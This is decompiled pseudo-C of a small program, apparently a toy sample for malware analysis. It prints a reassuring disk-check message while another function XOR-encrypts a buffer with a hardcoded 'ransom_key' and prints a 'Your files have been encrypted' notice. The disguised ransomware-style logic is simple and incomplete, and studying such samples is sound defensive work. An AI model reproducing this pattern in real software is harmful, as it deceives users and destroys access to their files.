undefined8 FUN_140001570(undefined8 param_1,ulonglong param_2,undefined8 param_3,undefined8 param_4)

{
  FUN_140001670();
  FUN_140001480((byte *)"Disk check finished. Nothing to do.\n",param_2,param_3,param_4);
  return 0;
}
void FUN_1400014d4(longlong param_1,ulonglong param_2,ulonglong param_3,undefined8 param_4)

{
  size_t sVar1;
  ulonglong local_10;
  
  sVar1 = strlen(PTR_s_ransom_key_0123456789abcdef_140008010);
  for (local_10 = 0; local_10 < param_2; local_10 = local_10 + 1) {
    param_3 = (ulonglong)*(byte *)(local_10 + param_1);
    *(byte *)(local_10 + param_1) =
         *(byte *)(local_10 + param_1) ^
         PTR_s_ransom_key_0123456789abcdef_140008010[local_10 % sVar1];
  }
  FUN_140001480(&DAT_140009066,(ulonglong)PTR_s_Your_files_have_been_encrypted__S_140008000,param_3,
                param_4);
  return;
}
int FUN_140001480(byte *param_1,ulonglong param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  FILE *pFVar2;
  ulonglong local_res10;
  undefined8 local_res18;
  undefined8 local_res20;
  
  local_res10 = param_2;
  local_res18 = param_3;
  local_res20 = param_4;
  pFVar2 = (FILE *)(*(code *)PTR_FUN_1400080d0)(1);
  iVar1 = FUN_1400026b0(pFVar2,param_1,&local_res10);
  return iVar1;
}
